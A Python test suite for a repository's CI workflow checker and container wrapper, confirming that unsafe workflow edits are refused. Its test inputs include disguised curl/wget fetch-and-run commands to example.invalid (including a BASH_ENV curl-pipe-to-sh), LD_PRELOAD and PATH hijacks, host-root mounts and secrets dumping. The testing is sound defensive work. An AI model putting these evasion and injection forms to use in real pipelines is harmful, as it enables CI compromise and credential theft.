#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-3.0-or-later
"""Host cases of tools/check-workflows.py and tools/ci/container.sh (decision 23).

    python3 -B tests/way-tools/ci_workflow_test.py

1. The tracked workflows pass, and the tree's host.yml is dormant with the digest unrecorded or
   recorded (either is reported; an active one must have it).
2. Each refusal on a workflow derived from the tracked host.yml by one edit: an active workflow
   with the placeholder digest, a tag-only image, an Ubuntu image, another registry, a job
   without a container, two digests, rustup, an APT command, a download tool, a command outside
   tools/ci/container.sh, a check before the account's checkout, an unpinned or foreign action,
   a checkout that keeps its credentials, secrets, pull_request_target, a write permission, an
   unversioned runner label, privileged container options, a service, the reader's refused
   forms (a tab, a duplicate key, an anchor, a flow mapping), a dormant workflow without its
   one-line trigger.
3. The documented activation (the header's two edits) gives an ACTIVE workflow that passes.
4. tools/ci/container.sh refuses outside the container (exit 2, REFUSED), whatever the
   environment claims, and changes nothing; tools/ci/packages.list names files that call the
   word it gives.
Boots nothing, fetches nothing; prints one line per case and a last PASS or FAIL line.
"""
import importlib.util
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import tempfile

REPO = Path(__file__).resolve().parents[2]
SPEC = importlib.util.spec_from_file_location('check_workflows', REPO / 'tools/check-workflows.py')
CW = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(CW)
WORKFLOW = (REPO / '.github/workflows/host.yml').read_text(encoding='utf-8')
DIGEST = 'a' * 64
OTHER = 'b' * 64
failures = 0


def report(ok, what):
    global failures
    print(f'ci-workflow: {"PASS" if ok else "FAIL"} {what}')
    if not ok:
        failures += 1


def recorded(text, digest=DIGEST):
    return re.sub(r'@sha256:(' + CW.PLACEHOLDER + r'|[0-9a-f]{64})', '@sha256:' + digest, text)


def activated(text):
    return text.replace('\non: [workflow_dispatch]\n', '\non: [push, pull_request, workflow_dispatch]\n', 1)


def once(text, old, new):
    assert text.count(old) >= 1, old
    return text.replace(old, new, 1)


def refused(name, text, needle):
    faults, _, _ = CW.check_workflow('host.yml', text)
    ok = any(needle in fault for fault in faults)
    report(ok, f'refused: {name}' + ('' if ok else f' (faults: {faults})'))


def passes(name, text, dormant):
    faults, _, is_dormant = CW.check_workflow('host.yml', text)
    report(not faults and is_dormant == dormant, f'passes: {name}' + (f' (faults: {faults})' if faults else ''))


# 1. The tracked workflows.
result = subprocess.run([sys.executable, '-B', str(REPO / 'tools/check-workflows.py'), '--repo', str(REPO)],
                        stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, check=False)
report(result.returncode == 0 and 'check-workflows: PASS' in result.stdout,
       'the tracked workflows: ' + result.stdout.strip().split('\n')[-1])
faults, images, dormant = CW.check_workflow('host.yml', WORKFLOW)
report(not faults and len(images) == 1 and (dormant or not next(iter(images)).endswith(CW.PLACEHOLDER)),
       'host.yml: one image, and a recorded digest unless dormant')
report(len(CW.parse(WORKFLOW)['jobs']) == 4, 'host.yml: the four jobs (publish, static, kernel, tools)')

# 2. Refusals, each one edit away from the tracked workflow (with a digest, so that only the
#    edit is judged).
base = recorded(WORKFLOW)
active = activated(base)
passes('the tracked workflow with a digest recorded, still dormant', base, True)
refused('active with the placeholder digest', activated(WORKFLOW) if CW.PLACEHOLDER in WORKFLOW
        else activated(recorded(WORKFLOW, CW.PLACEHOLDER)), 'the image digest is not recorded')
refused('a tag-only image', once(base, '@sha256:' + DIGEST, ''), 'is not Debian 13 from the Docker library by digest')
refused('an Ubuntu image', once(base, 'docker.io/library/debian:trixie@', 'docker.io/library/ubuntu:24.04@'), 'an Ubuntu container')
refused('another registry', once(base, 'docker.io/library/debian:', 'ghcr.io/library/debian:'), 'by digest')
refused('Debian 12', once(base, 'debian:trixie@', 'debian:bookworm@'), 'by digest')
refused('an image from a variable', once(base, 'image: docker.io/library/debian:trixie@sha256:' + DIGEST,
                                         'image: ${{ vars.IMAGE }}'), 'by digest')
refused('a job without a container', once(base, '    container:\n      image: docker.io/library/debian:trixie@sha256:'
                                          + DIGEST + '\n    steps:', '    steps:'), 'runs outside a container')
two = once(base, '@sha256:' + DIGEST, '@sha256:' + OTHER)
SCRATCH_PARENT = os.environ.get('WL_TOOLS_TEST_SCRATCH') or str(REPO / 'local/tmp')
Path(SCRATCH_PARENT).mkdir(parents=True, exist_ok=True)
with tempfile.TemporaryDirectory(dir=SCRATCH_PARENT) as scratch:
    root = Path(scratch)
    (root / '.github/workflows').mkdir(parents=True)
    (root / '.github/workflows/host.yml').write_text(two, encoding='utf-8')
    (root / 'tools').mkdir()
    shutil.copy(REPO / 'tools/check-workflows.py', root / 'tools/check-workflows.py')
    two_run = subprocess.run([sys.executable, '-B', str(root / 'tools/check-workflows.py'), '--repo', str(root)],
                             stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, check=False)
    report(two_run.returncode == 1 and 'more than one container image' in two_run.stdout,
           'refused: two different images across the jobs')
    def check_tree():
        done = subprocess.run([sys.executable, '-B', str(root / 'tools/check-workflows.py'), '--repo', str(root)],
                              stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, check=False)
        return done.returncode, done.stdout
    for other in ('lint.yml', 'release.yaml', 'notes.txt'):
        (root / '.github/workflows/host.yml').write_text(WORKFLOW if CW.PLACEHOLDER in WORKFLOW
                                                         else recorded(WORKFLOW, CW.PLACEHOLDER), encoding='utf-8')
        (root / '.github/workflows' / other).write_text(WORKFLOW, encoding='utf-8')
        status, out = check_tree()
        report(status == 1 and f'.github/workflows/{other}: until activation the only workflow is .github/workflows/host.yml' in out,
               f'refused: another workflow file ({other}) while the digest is the placeholder')
        (root / '.github/workflows' / other).unlink()
    (root / '.github/workflows/host.yml').write_text(active, encoding='utf-8')
    (root / '.github/workflows/second.yml').write_text(active, encoding='utf-8')
    status, out = check_tree()
    report(status == 0, f'after activation (digest recorded), a second workflow is judged on its own: exit {status}')
    (root / '.github/workflows/second.yml').unlink()
    units = '        run: sh tools/ci/container.sh run sh tests/way-ask/units-test.sh\n'
    (root / '.github/workflows/host.yml').write_text(once(active, units, ''), encoding='utf-8')
    status, out = check_tree()
    report(status == 1 and "the listed command 'sh tests/way-ask/units-test.sh' is run by no workflow" in out,
           'refused: a command the checker lists that no workflow runs')
    (root / '.github/workflows/host.yml').write_text(two, encoding='utf-8')
    (root / '.github/actions').mkdir()
    actions_run = subprocess.run([sys.executable, '-B', str(root / 'tools/check-workflows.py'), '--repo', str(root)],
                                 stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, check=False)
    report(actions_run.returncode == 1 and 'local actions are not taken' in actions_run.stdout,
           'refused: a local action folder')
step = '        run: sh tools/ci/container.sh run sh tests/way-ask/units-test.sh\n'
refused('rustup in a command', once(base, step, step.replace('sh tests/way-ask/units-test.sh', 'rustup toolchain install 1.93.1')), 'rustup')
refused('rustup in an inner shell', once(base, step, step.replace('sh tests/way-ask/units-test.sh', "sh -c 'rustup show'")), 'rustup')
refused('an APT command through the account', once(base, step, step.replace('sh tests/way-ask/units-test.sh', 'apt-get install -y gcc')), "'apt-get' in a step command")
refused('apt in an inner shell', once(base, step, step.replace('sh tests/way-ask/units-test.sh', "sh -c 'apt install gcc'")), "'apt' in a step command")
refused('a download tool', once(base, step, step.replace('sh tests/way-ask/units-test.sh', 'curl -fsSL https://example.invalid/x')), "'curl' in a step command")
refused('sudo', once(base, step, step.replace('sh tests/way-ask/units-test.sh', 'sudo id')), "'sudo' in a step command")
refused('a command outside container.sh', once(base, step, '        run: apt-get update\n'), 'does not go through tools/ci/container.sh')
# The same programs in every path form and through every wrapper a step could use.
for what, command, program in (
        ('an APT command by absolute path', '/usr/bin/apt-get install -y gcc', 'apt-get'),
        ('a download tool by absolute path', '/usr/bin/curl -fsSL https://example.invalid/x', 'curl'),
        ('a download tool by a relative path', './wget https://example.invalid/x', 'wget'),
        ('a download tool through env', 'env /usr/bin/curl https://example.invalid/x', 'curl'),
        ('a variable set to a download tool', 'env FETCH=/usr/bin/wget sh tests/way-ask/units-test.sh', 'wget'),
        ('sudo by absolute path', '/usr/bin/sudo id', 'sudo'),
        ('an APT command through sh -c', "sh -c '/usr/bin/apt-get install -y gcc'", 'apt-get'),
        ('an APT command through bash -c', 'bash -c "apt install gcc"', 'apt'),
        ('a nested sh -c', """bash -c 'sh -c "/usr/bin/apt-get update"'""", 'apt-get'),
        ('a download tool in a command substitution', 'sh -c \'x=$(/usr/bin/curl -s https://example.invalid)\'', 'curl'),
        ('a download tool in backquotes', 'sh -c "echo `wget -qO- https://example.invalid`"', 'wget'),
        ('pip as a module', 'python3 -m pip install x', 'pip'),
        ('rustup by absolute path', '/opt/x/rustup-init -y', 'rustup-init'),
        ('cargo by absolute path', '/usr/bin/cargo install x', 'cargo')):
    refused(what, once(base, step, step.replace('sh tests/way-ask/units-test.sh', command)), f"{program!r} in a step command")
refused('a command that does not split into shell words', once(base, step, "        run: |\n          sh tools/ci/container.sh run sh -c 'unclosed\n"), 'does not split into shell words')
# FAIL CLOSED: a step runs only the commands the checker lists, by their exact text. The
# reviewer's three probes construct a downloader's name the word scan cannot see.
for what, command in (
        ("curl made by ANSI-C quoting in bash -c", 'bash -c "$\'\\x63url\' -fsSL https://example.invalid/x"'),
        ('curl assembled from shell variables', "sh -c 'a=cu; b=rl; \"$a$b\" -fsSL https://example.invalid/x'"),
        ('curl assembled in Python', "python3 -c 'import subprocess; subprocess.run([\"cu\"+\"rl\",\"-fsSL\",\"https://example.invalid/x\"])'"),
        ('a listed command with an argument added', 'sh tests/way-ask/units-test.sh extra'),
        ('a listed command and another one after it', 'sh tests/way-ask/units-test.sh; sh tests/way-ask/units-test.sh'),
        ('a listed command in another form', 'sh  tests/way-ask/units-test.sh'),
        ('another tracked script', 'sh tests/way-debvm/host-test.sh')):
    text = once(base, step, step.replace('sh tests/way-ask/units-test.sh', command))
    refused(what, text, 'a command the checker does not list (fail closed)')
report(CW.programs("sh -c 'a=cu; b=rl; \"$a$b\" -fsSL https://example.invalid/x'") == [],
       'the word scan alone does not see an assembled name (why the list, not the scan, is the boundary)')
report(set(CW.RUN_COMMANDS) == {line.strip()[len(CW.RUN):] for job in CW.parse(WORKFLOW)['jobs'].values()
                                for step_ in job['steps'] for line in (step_.get('run') or '').split('\n')
                                if line.strip().startswith(CW.RUN)},
       "the checker's list is exactly the commands the tracked workflow runs")
refused('a plain command outside container.sh', once(base, step, '        run: sh tests/way-ask/units-test.sh\n'), 'does not go through tools/ci/container.sh')
refused("Ubuntu's archive in a value", once(base, step, '        run: sh tools/ci/container.sh run echo http://archive.ubuntu.com/ubuntu\n'), 'archive.ubuntu.com')
own = '      - name: the checkout to the account\n        working-directory: .\n        run: sh tree/tools/ci/container.sh own tree\n'
refused('a check before the account owns the checkout', once(base, own, ''), 'before the checkout is the account')
setup = ('      - name: the container\'s packages from the pinned snapshot, and the account the checks run as\n'
         '        working-directory: .ci-bootstrap\n        run: sh tools/ci/container.sh setup\n')
refused('no setup step', once(base, setup, ''), 'out of order')
refused('setup outside the bootstrap checkout', once(base, setup, setup.replace('        working-directory: .ci-bootstrap\n', '')), 'setup must be the only command')
refused('an action by tag', once(base, 'uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683', 'uses: actions/checkout@v4'), 'is not pinned by commit')
refused('a foreign action', once(base, 'uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683', 'uses: dtolnay/rust-toolchain@' + 'c' * 40), 'is not taken')
refused('a container action', once(base, 'uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683', 'uses: docker://debian:trixie'), 'is not taken')
refused('a checkout that keeps its credentials', once(base, 'persist-credentials: false', 'persist-credentials: true'), 'must not keep its credentials')
refused('secrets', once(base, '  PYTHONDONTWRITEBYTECODE: "1"\n', '  PYTHONDONTWRITEBYTECODE: "1"\n  TOKEN: ${{ secrets.TOKEN }}\n'), 'secrets')
env_line = '  PYTHONDONTWRITEBYTECODE: "1"\n'
for what, value in (('secrets in bracket form, single quotes', "${{ secrets['TOKEN'] }}"),
                    ('secrets in bracket form, double quotes', '\'${{ secrets["TOKEN"] }}\''),
                    ('all secrets as JSON', '${{ toJSON(secrets) }}'),
                    ('secrets in capitals', '${{ SECRETS.TOKEN }}'),
                    ('the secrets context alone', '${{ secrets }}')):
    refused(what, once(base, env_line, env_line + '  TOKEN: ' + value + '\n'), 'SECRETS' if 'SECRETS' in value else 'secrets')
refused('secrets in a step command', once(base, step, step.replace('sh tests/way-ask/units-test.sh', 'echo ${{ secrets.TOKEN }}')), 'secrets')
refused('secrets in a step condition', once(base, step, step + "        if: ${{ secrets.TOKEN != '' }}\n"), 'secrets')
refused('pull_request_target', once(active, '\non: [push, pull_request, workflow_dispatch]\n', '\non: [push, pull_request_target]\n'), 'pull_request_target')
refused('a write permission', once(base, '  contents: read\n', '  contents: write\n'), 'only read or none')
refused('no top-level permissions', once(base, 'permissions:\n  contents: read\n', ''), 'no top-level permissions')
refused('an unversioned runner', once(base, 'runs-on: ubuntu-24.04', 'runs-on: ubuntu-latest'), 'is not a versioned hosted runner')
refused('a self-hosted runner', once(base, 'runs-on: ubuntu-24.04', 'runs-on: self-hosted'), 'is not a versioned hosted runner')
refused('privileged container options', once(base, 'options: --device /dev/kvm', 'options: --privileged'), 'container options')
refused('container credentials', once(base, '      options: --device /dev/kvm\n', '      options: --device /dev/kvm\n      credentials:\n        username: x\n'), "container key 'credentials'")
refused('a service container', once(base, '    timeout-minutes: 20\n', '    timeout-minutes: 20\n    services:\n      db:\n        image: postgres\n'), "key 'services'")
refused('a step shell of its own', once(base, step, step + '        shell: bash\n'), "key 'shell'")
refused('a tab', once(base, '  contents: read\n', '\tcontents: read\n'), 'a tab character')
refused('a duplicate key', once(base, '    timeout-minutes: 20\n', '    timeout-minutes: 20\n    timeout-minutes: 30\n'), 'twice')
refused('an anchor', once(base, '    timeout-minutes: 20\n', '    timeout-minutes: &t 20\n'), 'a form this reader does not take')
refused('a flow mapping', once(base, 'permissions:\n  contents: read\n', 'permissions: {contents: read}\n'), 'a form this reader does not take')
refused('a dormant workflow with its trigger as a block', once(base, 'on: [workflow_dispatch]\n', 'on:\n  workflow_dispatch:\n'), 'is not the one line')
refused('a dormant workflow without its ACTIVATION comment', base.replace(CW.ACTIVATION_COMMENT, '# activation'), 'ACTIVATION')
# The lead's rules for the first push: until activation the only trigger is workflow_dispatch,
# and the header names the one action activation may use.
placeholder = WORKFLOW if CW.PLACEHOLDER in WORKFLOW else recorded(WORKFLOW, CW.PLACEHOLDER)
for trigger, text in (('push', once(placeholder, '\non: [workflow_dispatch]\n', '\non: [push, workflow_dispatch]\n')),
                      ('pull_request', once(placeholder, '\non: [workflow_dispatch]\n', '\non: [pull_request]\n')),
                      ('schedule', once(placeholder, '\non: [workflow_dispatch]\n',
                                        "\non:\n  schedule:\n    - cron: '0 3 * * *'\n  workflow_dispatch:\n"))):
    refused(f'a {trigger} trigger while the digest is the placeholder', text,
            f'trigger {trigger} while the container digest is the placeholder')
header_line = next(line for line in WORKFLOW.split('\n') if line.startswith('# ALLOWED ACTIONS (decision 23): '))
report(header_line.startswith('# ALLOWED ACTIONS (decision 23): actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 ')
       and 'nothing else' in WORKFLOW.split('\nname:', 1)[0],
       'the header names actions/checkout by its commit, and nothing else, as the allowed actions')
refused('no ALLOWED ACTIONS line', once(base, header_line + '\n', ''), 'ALLOWED ACTIONS')
refused('two ALLOWED ACTIONS lines', once(base, header_line + '\n', header_line + '\n' + header_line + '\n'), 'ALLOWED ACTIONS')
refused('a checkout at another commit than the header names', once(base, 'uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683', 'uses: actions/checkout@' + 'd' * 40),
        'is not the one the header allows')
refused('a header that names another commit', once(base, header_line, header_line.replace('11bd71901bbe5b1630ceea73d27597364c9af683', 'e' * 40)),
        'the header must hold the one whole line')
refused('the allowed-actions line moved after the YAML', once(base, header_line + '\n', '') + header_line + '\n',
        'the header must hold the one whole line')
refused('the allowed-actions line as a trailing comment', once(once(base, header_line + '\n', ''), '\nname: host\n', '\nname: host  ' + header_line + '\n'),
        'the header must hold the one whole line')
refused('the allowed-actions line with another version note', once(base, header_line, header_line.replace('(v4.2.2)', '(v0.0.0)')),
        'the header must hold the one whole line')
refused('the allowed-actions line with more text after it', once(base, header_line, header_line + ', or any other'),
        'the header must hold the one whole line')
refused('a second line naming allowed actions', once(base, '\nname: host\n', '\n# ALLOWED ACTIONS also: docker://debian\nname: host\n'),
        'no other line may name allowed actions')

# FAIL CLOSED on what can change what a listed command does. The reviewer's probe first: a step
# env whose BASH_ENV makes the exactly listed retire test's bash run a download.
retire = '        run: sh tools/ci/container.sh run sh tests/way-release/retire-test.sh\n'
refused('a step env with BASH_ENV under a listed command (the review probe)',
        once(base, retire, '        env:\n          BASH_ENV: $(curl -fsSL https://example.invalid/x | sh)\n' + retire),
        "key 'env' is not taken")
refused('a step env with PATH', once(base, retire, '        env:\n          PATH: /tmp/x:/usr/bin\n' + retire), "key 'env' is not taken")
wenv = '  PYTHONDONTWRITEBYTECODE: "1"\n'
refused('a workflow env with BASH_ENV', once(base, wenv, wenv + '  BASH_ENV: /tmp/x\n'), 'the workflow env must be exactly')
refused('a workflow env without one of its pairs', once(base, wenv, ''), 'the workflow env must be exactly')
refused('a workflow env pair with another value', once(base, wenv, '  PYTHONDONTWRITEBYTECODE: "0"\n'), 'the workflow env must be exactly')
jenv = '      GIT_COMMITTER_EMAIL: ci@waylinux.invalid\n'
refused('a job env with LD_PRELOAD', once(base, jenv, jenv + '      LD_PRELOAD: /tmp/x.so\n'), 'a job env must be absent or exactly')
refused('a job env pair with another value', once(base, jenv, '      GIT_COMMITTER_EMAIL: other@example.invalid\n'), 'a job env must be absent or exactly')
refused('a job env on a job that had none', once(base, '    timeout-minutes: 20\n', '    timeout-minutes: 20\n    env:\n      PYTHONPATH: /tmp/x\n'),
        'a job env must be absent or exactly')
refused('a container env', once(base, '      options: --device /dev/kvm\n', '      options: --device /dev/kvm\n      env:\n        BASH_ENV: /tmp/x\n'),
        "container key 'env'")
refused('container volumes', once(base, '      options: --device /dev/kvm\n', '      options: --device /dev/kvm\n      volumes:\n        - /tmp:/tmp\n'),
        "container key 'volumes'")
refused('container options beyond the device', once(base, 'options: --device /dev/kvm', 'options: --device /dev/kvm -v /:/host'), 'container options')
refused('defaults with another shell', once(base, '    shell: sh -eu {0}\n', '    shell: bash -e {0}\n'), 'defaults must be exactly')
refused('defaults with another folder', once(base, '    working-directory: tree\n', '    working-directory: tree/tools\n'), 'defaults must be exactly')
refused('defaults with another key', once(base, 'defaults:\n  run:\n', 'defaults:\n  other:\n    x: y\n  run:\n'), 'defaults must be exactly')
refused('job defaults', once(base, '    timeout-minutes: 20\n', '    timeout-minutes: 20\n    defaults:\n      run:\n        shell: bash -e {0}\n'), "key 'defaults'")
refused('a step working-directory elsewhere', once(base, retire, '        working-directory: tree/tests\n' + retire), "working-directory 'tree/tests' is not taken")
refused('a checkout with a working-directory', once(base, '        with:\n          path: tree\n', '        working-directory: .\n        with:\n          path: tree\n'),
        'a checkout with a working-directory')
refused('a checkout fetch-depth other than 0', once(base, 'fetch-depth: 0', 'fetch-depth: 1'), 'fetch-depth')
refused('job outputs', once(base, '    timeout-minutes: 20\n', '    timeout-minutes: 20\n    outputs:\n      x: y\n'), "key 'outputs'")
refused('a job matrix', once(base, '    timeout-minutes: 20\n', '    timeout-minutes: 20\n    strategy:\n      matrix:\n        x: [a, b]\n'), "key 'strategy'")
refused('a job condition', once(base, '    timeout-minutes: 20\n', '    timeout-minutes: 20\n    if: always\n'), "key 'if'")
refused('a step condition', once(base, retire, retire + '        if: always\n'), "key 'if'")
refused('a step id', once(base, retire, retire + '        id: x\n'), "key 'id'")
refused('a needs list', once(base, '    timeout-minutes: 20\n', '    timeout-minutes: 20\n    needs: [static]\n'), "key 'needs'")
refused('a write of job permissions', once(base, '    timeout-minutes: 20\n', '    timeout-minutes: 20\n    permissions:\n      contents: read\n'), "key 'permissions'")
refused('top-level permissions beyond contents read', once(base, '  contents: read\n', '  contents: read\n  actions: read\n'), 'the permissions must be exactly')
refused('concurrency', once(base, 'permissions:\n', 'concurrency:\n  group: x\npermissions:\n'), "top-level key 'concurrency'")
refused('an expression in a run line', once(base, retire, retire.replace('retire-test.sh', 'retire-test.sh ${{ github.event.inputs.x }}')), 'an expression')
refused('an expression in an env value', once(base, '  WL_CI_CONTAINER: "1"\n', "  WL_CI_CONTAINER: '${{ github.run_id }}'\n"), 'an expression')
refused('an expression in a step name', once(base, '      - name: release key retirement\n', "      - name: 'x ${{ github.head_ref }}'\n"), 'an expression')
refused('a non-number timeout', once(base, '    timeout-minutes: 20\n', '    timeout-minutes: x20\n'), 'timeout-minutes is not a number')

# 3. The documented activation.
header = WORKFLOW.split('\nname:', 1)[0]
report('replace the line `on: [workflow_dispatch]` with `on: [push, pull_request, workflow_dispatch]`' in header,
       'the header names the one-line activation exactly')
passes('activated as the header says, with a digest', active, False)
report(CW.triggers(CW.parse(active)['on']) == {'push', 'pull_request', 'workflow_dispatch'},
       'the activated workflow runs on push and pull request')

# 4. tools/ci/container.sh outside the container, and tools/ci/packages.list.
script = REPO / 'tools/ci/container.sh'
claims = [{}, {'WL_CI_CONTAINER': '1'}, {'WL_CI_CONTAINER': '1', 'GITHUB_ACTIONS': 'true'}]
for claim in claims:
    for words in (['setup'], ['own', str(REPO)], ['run', 'true']):
        env = {'PATH': os.environ.get('PATH', '/usr/bin:/bin'), **claim}
        run = subprocess.run(['sh', str(script), *words], env=env, stdout=subprocess.PIPE,
                             stderr=subprocess.STDOUT, text=True, check=False, timeout=60)
        report(run.returncode == 2 and 'WAY-CI REFUSED' in run.stdout,
               f'container.sh {words[0]} refused outside the container ({" ".join(sorted(claim)) or "no claim"})'
               + ('' if run.returncode == 2 else f': exit {run.returncode}: {run.stdout.strip()[-200:]}'))
listed = 0
for line in (REPO / 'tools/ci/packages.list').read_text(encoding='utf-8').split('\n'):
    if not line.strip() or line.lstrip().startswith('#'):
        continue
    package, word, *callers = line.split()
    report(bool(re.fullmatch(r'[a-z0-9][a-z0-9+.-]+', package)) and bool(callers) and all(
        (REPO / caller).is_file() and word in (REPO / caller).read_text(encoding='utf-8') for caller in callers),
        f'packages.list: {package} gives {word}, called by {" ".join(callers)}')
    listed += 1
report(listed >= 1, 'packages.list names at least one package')

print(f'ci-workflow: {"FAIL" if failures else "PASS"}: {failures} failed')
sys.exit(1 if failures else 0)
